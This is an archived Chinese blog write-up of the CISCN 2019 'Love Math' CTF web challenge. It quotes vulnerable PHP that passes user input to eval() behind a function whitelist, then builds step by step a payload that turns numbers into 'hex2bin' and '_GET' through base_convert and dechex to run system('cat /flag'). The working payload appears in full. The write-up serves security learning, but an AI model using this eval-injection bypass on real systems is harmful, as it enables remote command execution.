---
title: '[CISCN 2019 初赛]Love Math'
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2022/03/18/187
published_at: '2022-03-18'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 这题把爷看懵了，看了半天wp才搞懂，果然web水平还是太低了/(ㄒoㄒ)/~~ 首先打开网页，直接就把源码给你…
license: 版权归原作者所有
content_hash: sha256:3ad5449355f70869b3cd71aec10a95a29e6027c103959387bb25d858669b0d0b
---

> **原文标题**：[CISCN 2019 初赛]Love Math
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2022/03/18/187>
> **发布日期**：2022-03-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这题把爷看懵了，看了半天wp才搞懂，果然web水平还是太低了/(ㄒoㄒ)/~~

首先打开网页，直接就把源码给你了，简单分析一下。

```
 <?php
error_reporting(0);
//听说你很喜欢数学，不知道你是否爱它胜过爱flag
if(!isset($_GET['c'])){
    show_source(__FILE__);
}else{
    //例子 c=20-1
    $content = $_GET['c'];
    if (strlen($content) >= 80) {
        die("太长了不会算");
    }
    $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]'];//黑名单
    foreach ($blacklist as $blackitem) {//检验有无黑名单里的东西
        if (preg_match('/' . $blackitem . '/m', $content)) {
            die("请不要输入奇奇怪怪的字符");
        }
    }
    //常用数学函数http://www.w3school.com.cn/php/php_ref_math.asp
    $whitelist = ['abs', 'acos', 'acosh', 'asin', 'asinh', 'atan2', 'atan', 'atanh', 'base_convert', 'bindec', 'ceil', 'cos', 'cosh', 'decbin', 'dechex', 'decoct', 'deg2rad', 'exp', 'expm1', 'floor', 'fmod', 'getrandmax', 'hexdec', 'hypot', 'is_finite', 'is_infinite', 'is_nan', 'lcg_value', 'log10', 'log1p', 'log', 'max', 'min', 'mt_getrandmax', 'mt_rand', 'mt_srand', 'octdec', 'pi', 'pow', 'rad2deg', 'rand', 'round', 'sin', 'sinh', 'sqrt', 'srand', 'tan', 'tanh'];
    preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);
    foreach ($used_funcs[0] as $func) {
        if (!in_array($func, $whitelist)) {
            die("请不要输入奇奇怪怪的函数");
        }
    }
    //帮你算出答案
    eval('echo '.$content.';');//直接执行字符串
}
```

首先看到eval()大家就都懂了，直接执行函数，我们平时写一句话木马经常用到这个东西，所以只要想个办法把c变成system(‘cat /flag’)之类的字符串，这样eval一执行我们就可以愉愉快快的拿flag，那么现在问题来了，怎么把那玩意儿构造出来呢。我们知道这个代码里不但有白名单而且还有黑名单，所以我们只能想办法用白名单里的东西把它整出来。我们知道php是可以直接替代的，如果你令$a=cat,那么$a flag也是可以直接找到flag的，所以先一步一步来吧，有个大致思路，怎么把它弄出来：

```
?c=($_GET[a])($_GET[b])&a=system&b=cat /flag//后面两个是传参,题目把东西都过滤的差不多了，只有数字，不可能有字母，所以用$_GET传参类似于上文的$a=cat。但是这里把[]过滤了，可以用{}代替
```

那现在问题来，怎么把字母整出来呢?

```
base_convert()	在任意进制之间转换数字。
dechex()	把十进制转换为十六进制
hex2bin()       将十六进制转换为字符串//不过这函数不在白名单内，得我们自己构造
```

```
base_convert(37907361743,10,36) => "hex2bin"
hex2bin("5f474554") => "_GET"//不能有字母，还是不行
dechex(1598506324) => "5f474554"
$pi=base_convert(37907361743,10,36)(dechex(1598506324))//即$pi="_GET"
?c=($$pi{pi})($$pi{abs})&pi=system&abs=cat/flag//即?c=($_GET[pi])($_GET[abs])&pi=system&abs=cat/flag(这里pi和abs是没被过滤的函数，我们当变量了)
```

经过组合,payload即

```
?c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));($$pi{pi})($$pi{abs})&pi=system&abs=cat /flag
```

赢!😘😘

//昨天做这个题不会，问了学长，学长温和的解惑了我不会的部分，并且告诉我：为了嘉然小姐，一定要成为有用的人！他真的。。。我哭死😭😭，为了然然，我一定要好好学web!!!!

![](./images/01.webp)

**很久之后。。。**

![](./images/02.webp)

**To be continued~~**
